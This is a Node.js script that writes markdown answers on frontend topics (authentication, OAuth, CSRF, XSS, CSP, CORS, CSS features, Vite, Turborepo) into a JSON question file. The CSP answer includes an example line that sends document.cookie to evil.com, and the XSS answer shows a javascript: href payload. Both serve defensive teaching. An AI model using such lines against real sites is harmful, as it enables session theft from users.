const fs = require('fs');
const e = {
"frontend-41": `**Frontend Authentication** involves verifying a user's identity and managing their session state securely in the browser.

### Modern Frontend Auth Patterns

\`\`\`mermaid
graph TB
    A[Frontend Auth] --> B["Cookie-Based (Session)"]
    A --> C["Token-Based (JWT)"]
    
    B --> B1["HttpOnly Cookie<br/>(Secure against XSS)"]
    C --> C1["Stored in Memory / LocalStorage<br/>(Vulnerable to XSS)"]
    
    B1 --> D["Backend reads cookie on request"]
    C1 --> E["Frontend attaches 'Authorization: Bearer' header"]
    
    style B1 fill:#10b981,color:#fff
    style C1 fill:#f59e0b,color:#fff
\`\`\`

### Best Practices in 2026
1. **Never store JWTs in \`localStorage\`**: This makes them accessible to XSS attacks. If you must use JWTs, store the short-lived access token in memory and the long-lived refresh token in an \`HttpOnly\`, \`Secure\` cookie.
2. **Use HttpOnly Cookies**: For first-party applications, cookie-based sessions (managed by frameworks like NextAuth/Auth.js) are much safer.
3. **OIDC/OAuth Providers**: Delegate auth to providers (Clerk, Auth0, Google) rather than rolling your own password hashing and reset flows.`,

"frontend-42": `**OAuth 2.0** is an authorization framework that allows a user to grant a third-party application limited access to their resources on another site, without sharing their password.

### The Authorization Code Flow

\`\`\`mermaid
sequenceDiagram
    participant User
    participant App as Your App (Client)
    participant Auth as Auth Server (Google)
    participant API as Resource Server
    
    User->>App: Clicks "Login with Google"
    App->>Auth: Redirects user with Client ID & Scope
    Auth-->>User: Prompts for consent
    User->>Auth: Approves access
    Auth-->>App: Redirects back with Authorization Code
    App->>Auth: Exchanges Code + Secret for Access Token (Backend to Backend)
    Auth-->>App: Returns Access Token (JWT)
    App->>API: Requests data using Access Token
    API-->>App: Returns User Data
\`\`\`

### Key Concepts
- **Client**: Your application.
- **Resource Owner**: The user.
- **Authorization Server**: The service handling login (Google, GitHub).
- **Resource Server**: The API holding the user's data.
- **Scopes**: Permissions requested (e.g., \`read:email\`).`,

"frontend-43": `**Sessions** and **JWTs (JSON Web Tokens)** are the two primary ways to maintain state in a stateless HTTP environment after a user logs in.

### The Core Difference

| Feature | Session (Stateful) | JWT (Stateless) |
|---------|--------------------|-----------------|
| **Storage** | Database/Redis on the server | Inside the token itself |
| **Validation** | Server checks DB for every request | Server verifies cryptographic signature |
| **Revocation** | Easy (Delete session from DB) | Hard (Cannot be revoked until expiration unless blacklisted) |
| **Size** | Tiny (Just a random ID string) | Large (Contains JSON payload + signature) |

### When to use which?
- **Use Sessions**: For standard web applications where the frontend and backend are tightly coupled (First-party auth). It is significantly more secure and allows immediate logout/revocation.
- **Use JWTs**: For Server-to-Server communication, Microservices, or API Gateways where validating a session against a database on every request is a bottleneck.`,

"frontend-44": `**CSRF (Cross-Site Request Forgery)** is an attack where a malicious website forces a user's web browser to perform an unwanted action on a trusted site where the user is currently authenticated.

### How it Works
1. You log into your bank (\`bank.com\`), which sets an auth cookie.
2. You visit a malicious site (\`evil.com\`).
3. \`evil.com\` contains a hidden form that submits to \`bank.com/transfer?amount=1000&to=hacker\`.
4. Your browser automatically includes your \`bank.com\` cookies in the request. The bank thinks YOU initiated it.

### Prevention Strategies

\`\`\`mermaid
graph LR
    P[CSRF Prevention] --> C["SameSite Cookie Attribute"]
    P --> T["Anti-CSRF Tokens"]
    
    C --> C1["SameSite=Lax (Default)<br/>SameSite=Strict"]
    T --> T1["Backend requires a unique<br/>token with every POST request"]
    
    style C1 fill:#10b981,color:#fff
    style T1 fill:#10b981,color:#fff
\`\`\`

The modern and most effective defense is setting your session cookies to \`SameSite=Lax\` or \`Strict\`. This instructs the browser *not* to send the cookie if the request originates from a different domain.`,

"frontend-45": `**XSS (Cross-Site Scripting)** is a vulnerability where an attacker injects malicious JavaScript into a trusted website, which is then executed by the victim's browser.

### Types of XSS
1. **Stored (Persistent)**: Malicious script is saved in the database (e.g., a forum comment).
2. **Reflected**: Malicious script is part of the URL/request and immediately echoed back by the server.
3. **DOM-based**: The vulnerability exists entirely in the client-side JavaScript modifying the DOM insecurely.

### Prevention in React/Modern Frameworks
React is heavily protected against XSS by default because it automatically **escapes** strings before rendering them to the DOM.

**How you get hacked anyway:**
1. Using \`dangerouslySetInnerHTML\` with unsanitized user input.
2. Rendering user input into \`href\` attributes (e.g., \`<a href={userInput}>\`). An attacker inputs \`javascript:alert('Hacked')\`.
3. Storing sensitive data (JWTs) in \`localStorage\`, where XSS scripts can steal them.`,

"frontend-46": `A **Content Security Policy (CSP)** is a crucial HTTP header that allows site operators to restrict the resources (such as JavaScript, CSS, Images) that a browser is allowed to load for a given page.

### Why it Matters
CSP is the ultimate defense-in-depth against **XSS (Cross-Site Scripting)**. Even if an attacker successfully injects a malicious \`<script>\` tag into your HTML, a strong CSP will block the browser from executing it.

### Example CSP Header
\`\`\`http
Content-Security-Policy: default-src 'self'; script-src 'self' https://trusted-analytics.com;
\`\`\`

### How it prevents attacks:
1. **Blocks Inline Scripts**: By default, it blocks \`<script>alert(1)</script>\` and inline event handlers like \`onclick="doSomething()"\`.
2. **Restricts Domains**: It prevents scripts from phoning home (e.g., \`fetch('https://evil.com/steal?data=' + document.cookie)\`) because \`evil.com\` is not in the allowed \`connect-src\`.`,

"frontend-47": `**CORS (Cross-Origin Resource Sharing)** is a browser security mechanism that restricts web pages from making requests to a different domain than the one that served the web page.

### The Problem
Browsers enforce the **Same-Origin Policy (SOP)**. If your frontend is on \`https://app.com\` and tries to fetch data from \`https://api.com\`, the browser blocks it by default to prevent malicious sites from reading your data.

### The CORS Handshake

\`\`\`mermaid
sequenceDiagram
    participant B as Browser (app.com)
    participant S as Server (api.com)
    
    B->>S: Preflight (OPTIONS request)<br/>"Can I send a POST?"
    S-->>B: "Yes, app.com is allowed to POST"
    B->>S: Actual POST request
    S-->>B: Response Data
\`\`\`

### How to Fix CORS Errors
CORS errors are **Server-Side** issues. The frontend cannot "bypass" CORS. The backend API must be configured to send the correct headers:
\`\`\`http
Access-Control-Allow-Origin: https://app.com
Access-Control-Allow-Methods: GET, POST, OPTIONS
\`\`\`
*(Note: Tools like Postman/cURL do not enforce CORS; it is strictly a browser security feature).*`,

"frontend-48": `**Dark Mode in Tailwind CSS** is exceptionally easy to implement. It relies on a specific variant (\`dark:\`) applied to utility classes.

### How it Works
\`\`\`html
<div class="bg-white text-black dark:bg-gray-900 dark:text-white">
  <h1>Hello World</h1>
</div>
\`\`\`

### Configuration Strategies
In Tailwind v3/v4, you configure how the dark mode is triggered:

1. **Media Strategy (Default)**: Uses the CSS \`@media (prefers-color-scheme: dark)\`. It automatically respects the user's OS settings.
2. **Selector Strategy (Class)**: You manually toggle a \`dark\` class on the \`<html>\` or \`<body>\` element using JavaScript. This allows users to manually switch modes in your app regardless of their OS setting.

\`\`\`css
/* Tailwind v4 CSS configuration */
@theme {
  /* No config needed, works out of the box */
}
/* To force selector mode in v4: */
@custom-variant dark (&:where(.dark, .dark *));
\`\`\`
`,

"frontend-49": `**Container Queries** (\`@container\`) are a CSS feature that allows you to style an element based on the size of its **parent container**, rather than the size of the entire browser viewport (which is what Media Queries do).

### Why They Are Revolutionary

\`\`\`mermaid
graph TB
    subgraph "Media Queries (The Past)"
        M1["Card changes layout<br/>only when SCREEN hits 768px"]
    end
    subgraph "Container Queries (The Future)"
        C1["Card changes layout<br/>when its PARENT is < 400px"]
        C2["Same Card component works perfectly<br/>in a Sidebar OR a Main layout!"]
        C1 --> C2
    end
    style M1 fill:#ef4444,color:#fff
    style C2 fill:#10b981,color:#fff
\`\`\`

### Implementation
1. Define a container:
\`\`\`css
.sidebar { container-type: inline-size; }
\`\`\`
2. Query the container:
\`\`\`css
.card { display: flex; flex-direction: row; }

/* If the sidebar is smaller than 400px, stack the card */
@container (max-width: 400px) {
  .card { flex-direction: column; }
}
\`\`\`
This enables true Component-Driven Design, where components are entirely independent of where they are placed.`,

"frontend-50": `**CSS Subgrid** is a feature of CSS Grid that allows nested grid items to participate in the sizing of their parent grid.

### The Problem It Solves
Historically, if you had a grid of Cards, and each Card had a Header, Body, and Footer, the Headers would not align with each other if the Body content varied in height. The inner grid of the Card was isolated from the outer grid.

### The Subgrid Solution
By setting \`grid-template-rows: subgrid;\` on the Card, the Card's children (Header, Body, Footer) snap to the tracks defined by the parent grid.

\`\`\`css
.card-grid {
  display: grid;
  grid-template-rows: auto 1fr auto; /* Defines the tracks for Header, Body, Footer */
}

.card {
  display: grid;
  grid-template-rows: subgrid; /* Inherits the tracks from .card-grid! */
  grid-row: span 3;
}
\`\`\`
Now, all headers in the row will perfectly align to match the tallest header, and all footers will perfectly align at the bottom.`,

"frontend-51": `**Cascade Layers (\`@layer\`)** are a modern CSS feature that gives developers explicit control over the CSS cascade and specificity, solving decades of CSS architecture problems.

### The Problem it Solves
Traditionally, if you imported a 3rd-party library (like Bootstrap), its high-specificity selectors (\`.nav .btn-primary\`) would override your custom utility classes (\`.bg-red\`), forcing you to use \`!important\`.

### How Layers Work
You define layers in order of priority. Styles in a later layer **always** override styles in an earlier layer, regardless of selector specificity.

\`\`\`css
@layer reset, framework, utilities;

@layer framework {
  /* High specificity, but lower layer priority */
  #app .framework-btn { background: blue; }
}

@layer utilities {
  /* Low specificity, but higher layer priority. THIS WINS! */
  .bg-red { background: red; }
}
\`\`\`
Tailwind v4 uses \`@layer\` heavily to ensure utility classes always beat base styles.`,

"frontend-52": `**Islands Architecture** (popularized by Astro) is a frontend pattern where the majority of the page is rendered as static HTML, with isolated "islands" of interactive JavaScript sprinkled in.

### The Concept

\`\`\`mermaid
graph TB
    subgraph "Islands Architecture Page"
        H["Static Header (0kb JS)"]
        N["Static Navigation (0kb JS)"]
        I1["React Carousel Island<br/>(Loads React & JS)"]
        F["Static Footer (0kb JS)"]
        I2["Vue Shopping Cart Island<br/>(Loads Vue & JS)"]
    end
    style H fill:#e5e7eb,color:#000
    style N fill:#e5e7eb,color:#000
    style F fill:#e5e7eb,color:#000
    style I1 fill:#6366f1,color:#fff
    style I2 fill:#10b981,color:#fff
\`\`\`

### Why it's Powerful
Instead of sending a massive React application to the browser just to render a mostly static blog post, the server renders everything to pure HTML.
JavaScript is only loaded and hydrated for specific, interactive components. 

### Partial Hydration
You can control exactly *when* an island hydrates:
- \`client:load\`: Hydrate immediately.
- \`client:visible\`: Hydrate only when the user scrolls it into view.`,

"frontend-53": `**Qwik** is a frontend framework built on the paradigm of **Resumability**, aiming to eliminate the hydration step entirely, resulting in zero Javascript execution on initial page load.

### Hydration vs Resumability

| Feature | Hydration (React/Next) | Resumability (Qwik) |
|---------|------------------------|---------------------|
| **Initial Load**| Server sends HTML + JS. | Server sends HTML + serialized state. |
| **Bootup** | Browser must execute JS to attach event listeners and rebuild state. | Browser does nothing. State is already serialized in the HTML. |
| **Interaction** | Waits for Hydration to finish. | Executes tiny chunks of JS *only* when the user interacts. |

### How Qwik Works
When a user clicks a button, Qwik lazy-loads the exact JavaScript closure needed for that specific \`onClick\` handler, and nothing else. It "resumes" the application from exactly where the server left off, rather than "replaying" or "hydrating" the app on the client.`,

"frontend-54": `**Signals** are a reactive state management primitive adopted by modern frameworks like Solid, Vue, Preact, and Angular. They offer fine-grained reactivity without the overhead of Virtual DOM diffing.

### How Signals Differ from React State

\`\`\`mermaid
graph TB
    subgraph "React (useState)"
        S1["State changes"] --> R1["Re-render entire Component"]
        R1 --> V1["Diff Virtual DOM"]
        V1 --> D1["Update real DOM"]
    end
    subgraph "Signals (Solid/Vue)"
        S2["Signal changes"] --> D2["Update EXACT DOM node directly"]
    end
    style V1 fill:#ef4444,color:#fff
    style D2 fill:#10b981,color:#fff
\`\`\`

### The Core Concept
A Signal is a wrapper around a value that tracks who is listening to it.
When you use a Signal inside a JSX expression in Solid.js, the framework subscribes *that specific DOM node* to the Signal. When the value changes, only that text node updates. The parent component **never re-renders**.

This provides incredible performance and eliminates the need for dependency arrays (\`useMemo\`, \`useCallback\`).`,

"frontend-55": `**Does React have Signals? No.** 
React's core philosophy is fundamentally different from Signal-based frameworks.

### The React Philosophy: "UI is a Function of State"
React operates on a pull-based model. When state changes, React re-executes the entire component function to generate a new UI description (Virtual DOM), diffs it against the old one, and commits the changes. React explicitly does *not* track exactly which variables are used in which DOM nodes.

### The React Compiler Alternative
Instead of adopting Signals (which would require a massive breaking change to React's mental model), the React team built the **React Compiler (React Forget)**.

The compiler analyzes your code at build time and automatically inserts caching (memoization). This achieves performance similar to Signals (avoiding unnecessary re-renders) while allowing developers to keep writing standard, top-down React code without learning new reactive primitives.`,

"frontend-56": `**TanStack Start** is a modern, full-stack React framework built around TanStack Router. It emerged as a strong alternative to Next.js and Remix.

### Key Differentiators

\`\`\`mermaid
graph LR
    TS[TanStack Start] --> R["Type-Safe Routing<br/>100% End-to-End"]
    TS --> D["Data Fetching<br/>Built on TanStack Query"]
    TS --> S["Server Functions<br/>Type-safe RPCs"]
    
    style TS fill:#f59e0b,color:#fff
    style R fill:#10b981,color:#fff
\`\`\`

### Why People Use It
1. **Unmatched Type Safety**: TanStack Router generates route trees at build time. It is impossible to link to a URL that doesn't exist, and search parameters are strictly typed and validated.
2. **First-Class TanStack Query**: While Next.js App Router forces you into Server Components and makes client-side data fetching awkward, TanStack Start embraces TanStack Query for seamless server-to-client data hydration.
3. **Agnostic Foundation**: It uses Vite and Vinxi under the hood, making it highly extensible compared to Next.js's proprietary Webpack/Turbopack setup.`,

"frontend-57": `**Vite** and **Webpack** are build tools/bundlers, but they operate on fundamentally different architectures. Vite has largely replaced Webpack as the standard for modern frontend development.

### The Core Difference: Dev Server Start Time

\`\`\`mermaid
graph TB
    subgraph "Webpack (Bundle-based)"
        W1["Crawl entire app"] --> W2["Build entire bundle"]
        W2 --> W3["Start Dev Server (Slow)"]
    end
    subgraph "Vite (ESM-based)"
        V1["Start Dev Server (Instant)"] --> V2["Browser requests a file"]
        V2 --> V3["Transform & serve single file"]
    end
    style W2 fill:#ef4444,color:#fff
    style V1 fill:#10b981,color:#fff
\`\`\`

### Why Vite Won
1. **Native ES Modules**: In dev mode, Vite serves source code over native browser ESM. It doesn't bundle your app at all during development.
2. **esbuild**: Vite uses esbuild (written in Go) for pre-bundling dependencies and transpiling TypeScript, which is 10-100x faster than Webpack's JavaScript-based loaders.
3. **Out-of-the-box Config**: Vite supports TS, JSX, CSS modules, and PostCSS with zero configuration. Webpack requires massive \`webpack.config.js\` files.`,

"frontend-58": `**HMR (Hot Module Replacement)** is a feature in modern bundlers (like Vite and Webpack) that allows modules in a browser to be replaced, added, or removed while an application is running, **without a full page reload**.

### Why it's Essential
Before HMR, changing a CSS file or a React component meant refreshing the entire page. This destroyed all application state (e.g., forms you had filled out, modals you had opened).

### How it Works
1. You save a file in your editor.
2. The bundler detects the change and recompiles *only* that specific module.
3. The bundler sends a message to the browser via WebSockets.
4. The browser's HMR runtime swaps the old module with the new one.
5. Framework-specific plugins (like React Refresh) ensure that the component is updated while preserving its local \`useState\`.`,

"frontend-59": `**Turborepo** is a high-performance build system for JavaScript and TypeScript monorepos, created by Vercel.

### The Problem It Solves
In a monorepo with multiple apps (Web, Mobile, Admin) and shared packages (UI, Core), running \`npm run build\` or \`npm test\` across the whole repository is incredibly slow and scales linearly with the size of the codebase.

### Core Features

\`\`\`mermaid
graph LR
    T[Turborepo] --> C["Remote Caching"]
    T --> P["Task Pipeline"]
    
    C --> C1["Never build the same<br/>code twice"]
    P --> P1["Run tasks concurrently<br/>based on dependencies"]
    
    style C1 fill:#10b981,color:#fff
    style P1 fill:#10b981,color:#fff
\`\`\`

1. **Caching**: If you haven't changed a package, Turbo skips the build step and instantly restores the output from the cache.
2. **Remote Caching**: Caches can be shared across your team and CI/CD. If your coworker built the app, you download their cache instead of rebuilding.
3. **Execution Order**: It understands the dependency graph and maximizes CPU usage by running tasks in parallel where possible.`,

"frontend-60": `A **Monorepo** (Monolithic Repository) is an architectural concept where a single version control repository holds the source code for multiple distinct applications and shared libraries.

### Monorepo vs Polyrepo (Many-repos)

| Feature | Monorepo | Polyrepo |
|---------|----------|----------|
| **Code Sharing** | Trivial (local imports) | Difficult (Requires publishing to npm) |
| **Refactoring** | Atomic commits across apps | Cross-repo PRs required |
| **Dependency Mgmt**| Single source of truth | Divergent versions across repos |
| **Tooling Setup** | Set up ESLint/TS once | Duplicate setup per repo |

### Why Use It?
If your company has a React Web App, a React Native Mobile App, and an Admin Dashboard, they likely share a Design System and API types. In a monorepo, updating a button component instantly reflects across all apps, and TypeScript will immediately catch if that change broke the mobile app.

**Tools:** Managed using Turborepo, Nx, or simply npm/pnpm Workspaces.`
};
const data = JSON.parse(fs.readFileSync('./scratch/frontend_100.json', 'utf8'));
let c = 0;
data.forEach(q => { if (e[q.id]) { q.answer = e[q.id]; c++; } });
fs.writeFileSync('./scratch/frontend_100.json', JSON.stringify(data, null, 2));
console.log(`Enhanced ${c} questions (41-60)`);
